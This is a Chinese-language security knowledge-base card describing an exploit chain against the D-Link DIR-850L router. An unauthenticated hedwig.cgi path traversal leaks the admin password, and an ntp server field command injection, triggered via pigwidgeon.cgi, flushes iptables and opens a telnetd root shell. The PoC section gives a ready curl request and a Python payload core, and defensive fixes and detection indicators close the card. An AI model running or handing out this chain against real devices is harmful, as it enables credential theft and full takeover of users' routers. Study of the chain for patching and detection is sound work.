---
id: iot-dlink-dir850l-hedwig-fatlady-service-traversal-ntp-command-injection-telnetd
title: D-Link DIR-850L 双漏洞链获取 root shell：hedwig.cgi 未授权 XML 经 fatlady service 路径穿越读取管理员明文口令，DEVICE.TIME ntp server 写入命令注入 + pigwidgeon 激活 telnetd
type: scenario
domain: iot
path: iot
technique: dlink-dir850l-hedwig-unauth-fatlady-service-traversal-ntp-command-injection-telnetd
tags:
- iot
- dlink
- router
- firmware
- cgi
- php
- unauthorized
- path-traversal
- command-injection
- telnetd
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1200
  verified_at: '2026-12-14T00:33:24+08:00'
  notes: 已对照原文文字核对：hedwig未授权XML、fatlady service路径穿越读DEVICE.ACCOUNT、挑战应答登录、DEVICE.TIME ntp server注入、pigwidgeon激活、telnetd取shell均与原文一致；原文图片为外链未抓取未能核对，最终shell为脚本注释所述，未在本机复跑
url: /docs/iot/iot-dlink-dir850l-hedwig-fatlady-service-traversal-ntp-command-injection-telnetd/
draft: false
kb_aliases:
- DIR-850L 获取 shell
- hedwig.cgi 未授权 XML
- fatlady.php service 路径穿越
- DEVICE.TIME.xml.php 命令注入
- pigwidgeon.cgi SETCFG ACTIVATE
- ntp server 命令注入
- telnetd -p 23090
---

## 一句话结论

D-Link DIR-850L 的 `hedwig.cgi` 在处理配置 XML 前不校验身份，且 `fatlady.php` 把 XML 中 `module/service` 的值直接拼进 `/htdocs/phplib/fatlady/<service>.php` 加载；用 `service=../../../htdocs/webinc/getcfg/DEVICE.ACCOUNT.xml` 路径穿越即可让后端加载 getcfg 模板，在响应里回显管理员明文口令。用该口令经 `/authentication.cgi` 挑战应答登录后，POST `/getcfg.php` 取 `DEVICE.TIME` 模板，把 `ntp/server` 改成 `metelesku; (命令) & exit;` 再交 `hedwig.cgi` 触发 `DEVICE.TIME.xml.php` 把该值写入服务脚本造成命令注入；最后 POST `/pigwidgeon.cgi` `ACTIONS=SETCFG,ACTIVATE` 激活服务执行脚本，用 `telnetd` 在 23090 端口获得 root shell。

## 原理

- **hedwig.cgi 未授权处理 XML**：`hedwigcgi_main` 只检查 `REQUEST_METHOD` 是否为 POST，随后 `cgibin_parse_request` 读取请求体 XML 写入 `/var/tmp/temp.xml`，再 `xmldbc_ephp` 执行 `fatlady.php`。全程没有会话/身份校验，任何能访问管理端口的人都能提交 XML（原文用 `Cookie: uid=demo` 之类的任意值即可）。
- **fatlady service 路径穿越**：`fatlady.php` 遍历 `$prefix/postxml/module`，取 `service` 字段拼成 `$target = "/htdocs/phplib/fatlady/".$service.".php"`，`isfile` 为真就 `dophp("load", $target)`。`service` 未做任何过滤，`../../../htdocs/webinc/getcfg/DEVICE.ACCOUNT.xml` 经 `..` 回溯后正好命中 `/htdocs/webinc/getcfg/DEVICE.ACCOUNT.xml.php`——这是 getcfg 体系里遍历 `/device/account/entry` 并回显 `<name>`/`<password>` 的模板，于是响应直接带出管理员明文口令。
- **挑战应答登录**：GET `/authentication.cgi` 返回 `uid` 与 `challenge`；以 `uid` 为 Cookie，POST `id=Admin&password=<MD5>`，其中 `password = MD5(key=明文口令, msg=用户名+challenge)`（脚本用 `hmac.new(password, username+challenge, "md5")` 计算）。拿到会话后即可调用需要登录的接口。
- **DEVICE.TIME 命令注入**：POST `/getcfg.php` `SERVICES=DEVICE.TIME` 会加载 `/htdocs/webinc/getcfg/DEVICE.TIME.xml.php`，返回时间/NTP 配置 XML。该模板用 `query("/device/time/ntp/server")` 取请求 XML 中 `<ntp><server>` 的值，并 `fwrite`（追加模式）写入某个服务脚本，值未转义。把 server 设为 `metelesku; (命令) & exit; ` 即可闭合/截断原赋值语句，让写入的内容在脚本执行时变成独立命令。
- **hedwig.cgi 二次触发**：把修改后的 DEVICE.TIME XML 再 POST 给 `hedwig.cgi`，fatlady 加载 `DEVICE.TIME.xml.php`，用攻击者提交的 server 值覆盖/追加写服务脚本。
- **pigwidgeon 激活执行**：POST `/pigwidgeon.cgi` `ACTIONS=SETCFG,ACTIVATE` 让服务重载配置并执行被写入的脚本，注入命令以 root 执行；脚本先清空 iptables 各表放行流量，再 `telnetd -p 23090 -l /bin/date` 起 telnet 服务，连接 23090 端口即得 shell。
- **为何成立（本质）**：整条链把「未授权的 XML 入口」当跳板，先经路径穿越读凭据，再利用配置值到 shell 脚本的无转义拼接执行命令；每一环都依赖固件把用户可控配置当作可信输入。

## 触发条件

- 设备为 D-Link DIR-850L 一类使用 cgibin/phpcgi + fatlady/getcfg 体系的固件（原文环境为 `DIR-850L Ver 1.14WW`，管理端口 8080；原文未给出完整受影响版本区间）。
- `hedwig.cgi` 可从攻击者位置访问且不要求有效会话；管理端口未做来源限制。
- `/htdocs/phplib/fatlady/` 下存在按 `service` 拼接加载的逻辑，且 `getcfg/` 下有会回显账户口令的模板。
- `DEVICE.TIME.xml.php` 的 `ntp/server` 值未转义即写入可执行脚本，且 `pigwidgeon.cgi` 能触发服务激活。
- 固件带 busybox telnetd，且注入命令可执行 `iptables`/`telnetd`。

## 利用步骤

1. 未授权读取口令：向 `/hedwig.cgi` POST 文本 XML，`Content-Type: text/xml`，Cookie 任意（如 `uid=whatever`），body 为 `<postxml><module><service>../../../htdocs/webinc/getcfg/DEVICE.ACCOUNT.xml</service></module></postxml>`；响应中 `<module>...` 部分回显账户条目，取 Admin 的明文 `<password>`。
2. 登录：GET `/authentication.cgi` 拿 `uid`/`challenge`；以 `uid` 为 Cookie，POST `id=Admin&password=MD5(key=口令, msg=Admin+challenge)` 到 `/authentication.cgi`，返回 `status: ok`。
3. 取模板：带登录后的 `uid` Cookie，POST `SERVICES=DEVICE.TIME` 到 `/getcfg.php`，得到 DEVICE.TIME 配置 XML。
4. 注入：把 XML 中 `<ntp><enable>` 置 1、`<ntp><server>` 置为 `metelesku; (命令) & exit; `、`<ntp6><enable>` 置 1，将该 XML POST 到 `/hedwig.cgi`（`Content-Type: text/xml`），触发 fatlady 加载 DEVICE.TIME.xml.php 把 server 值写入服务脚本。
5. 激活：POST `ACTIONS=SETCFG,ACTIVATE` 到 `/pigwidgeon.cgi`，服务脚本执行，注入命令以 root 运行。
6. 取 shell：注入命令为 `iptables` 清表放行 + `telnetd -p 23090 -l /bin/date`；`telnet <target> 23090` 获得 shell（原文脚本注释如此）。

## PoC

未授权口令泄露：

```bash
curl -d '<?xml version="1.0" encoding="utf-8"?><postxml><module><service>../../../htdocs/webinc/getcfg/DEVICE.ACCOUNT.xml</service></module></postxml>' \
  -b "uid=demo" -H "Content-Type: text/xml" "http://<target>:8080/hedwig.cgi"
```

响应中 `<entry>` 直接包含 `<name>Admin</name><password>...明文口令...</password>`。

注入与激活核心（Python，省略登录与 XML 解析细节，原文脚本用 requests+lxml）：

```python
CMD = ";".join([
    "iptables -F", "iptables -X", "iptables -t nat -F", "iptables -t nat -X",
    "iptables -t mangle -F", "iptables -t mangle -X",
    "iptables -P INPUT ACCEPT", "iptables -P FORWARD ACCEPT", "iptables -P OUTPUT ACCEPT",
    "telnetd -p 23090 -l /bin/date",
])
# 1) GET /authentication.cgi -> uid, challenge；2) POST id=Admin&password=md5(口令, Admin+challenge)
# 3) POST /getcfg.php SERVICES=DEVICE.TIME 取 XML
tree.xpath("//ntp/enable")[0].text = "1"
tree.xpath("//ntp/server")[0].text = "metelesku; (" + CMD + ") & exit; "
tree.xpath("//ntp6/enable")[0].text = "1"
# 4) POST 修改后的 XML 到 /hedwig.cgi（text/xml）
# 5) POST /pigwidgeon.cgi ACTIONS=SETCFG,ACTIVATE
```

之后 `telnet <target> 23090` 取 shell。

## 变体与关联

- **变体**：`service` 路径穿越可加载 `getcfg/` 下任意 `.xml.php` 模板（不止 DEVICE.ACCOUNT），按需读取其它配置或触发对应模板行为；口令泄露也可换成直接走 `getcfg.php` 的未授权加载路径。
- **变体**：DEVICE.TIME 之外的 getcfg 模板若同样把用户 XML 字段写入脚本/命令，也可作为命令注入点；激活接口不一定是 pigwidgeon，凡能触发服务重载的 CGI 均可。
- **关联**：[[iot-dlink-getcfg-php-cve-2018-7034-account-disclosure]]（getcfg.php 换行注入直接读 DEVICE.ACCOUNT，与本卡 hedwig+fatlady 入口不同，但共用 getcfg 模板）；[[iot-dlink-dir615-645-815-service-cgi-event-command-injection]]（同族 D-Link service.cgi 命令注入）；[[binary-pwn-stack-mips-hedwig-cgi-uid-rop]] 与 [[binary-pwn-stack-dir815-hedwig-second-sprintf-post-uid-vartmp-rop]]（DIR-815 hedwig 栈溢出，属于另一类内存破坏漏洞，不要与本卡的配置注入混淆）。
- **边界**：CGI 路径、模板名与字段结构随固件版本变化；新固件可能给 hedwig 加鉴权、过滤 `service` 或转义 ntp server，链即失效；原文未给出受影响版本区间，复现需按具体固件确认。

## 检测与防御

- **修复**：升级固件；`hedwig.cgi` 等配置入口强制会话校验并校验 CSRF；`fatlady.php` 对 `service` 做白名单（只允许 `[A-Za-z0-9_]`）并禁止 `..`；`DEVICE.TIME.xml.php` 对 ntp server 等写入脚本的字段做严格字符白名单与 shell 转义。
- **检测**：管理接口出现 `service` 含 `../` 的 XML、ntp server 含 `;`、`&`、`(`、`exit` 等 shell 元字符；设备上出现 `telnetd -p 23090` 进程、iptables 被整体清空、异常的服务激活请求。
- **加固**：管理端口仅 LAN 可达，禁止 WAN 侧暴露；关闭不必要的 telnetd；对配置变更做审计与签名。
